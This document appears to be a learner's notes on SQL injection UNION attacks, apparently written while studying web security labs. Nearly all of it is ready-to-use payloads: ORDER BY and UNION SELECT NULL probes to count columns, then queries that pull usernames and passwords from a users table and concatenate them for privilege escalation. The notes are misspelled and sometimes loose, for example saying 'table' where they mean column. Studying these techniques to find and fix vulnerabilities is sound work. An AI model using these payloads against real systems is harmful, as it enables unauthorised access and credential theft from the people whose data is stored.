# SQL injection UNION attack


## Determining the number of columns

- First Meathod

1. Enter ' ORDER BY 1-- then, 
         ' ORDER BY 2-- etc, this helps so you dont need to know any names of the column

2. When the specified column index exceeds the number of actual columns in the result set, the database returns an error

3. Error might show in the HTTP response or just a generic response


- Second Meathod

1. Enter ' UNION SELECT NULL--
         ' UNION SELECT NULL,NULL-- etc, 

2. If the number of nulls does not match the number of columns, the database returns an error

## Database specific syntax

' UNION SELECT NULL FROM DUAL--

What this payload does is it specifically looks for the DUAL table 

## Finding columns with a useful data type(with text in it)

Enter ' UNION SELECT 'a',NULL,NULL,NULL--
      ' UNION SELECT NULL,'a',NULL,NULL-- etc until it shows result emaning the data is in that specific table

## Using a SQL injection UNION attack to retrieve interesting data(username and passwords)

Enter ' UNION SELECT username, password FROM users-- 

From this you can get passwords such as admins username and its password leading to PRIVELAGE ESCALATION or other users passwords

In order to perform this attack, you need to know that there is a table called 'users' with two columns called 'username' and 'password', without this information you would have to guess the tables and columns

## Retrieving multiple values within a single column

Enter ' UNION SELECT username || '~' || password FROM users--

What this does is like previously it gets the admins or another persons password but this time it concatinates it like 'username~password'

Enter ' UNION SELECT NULL, username || '~' || password FROM users--

and this to get from SPECIFIC table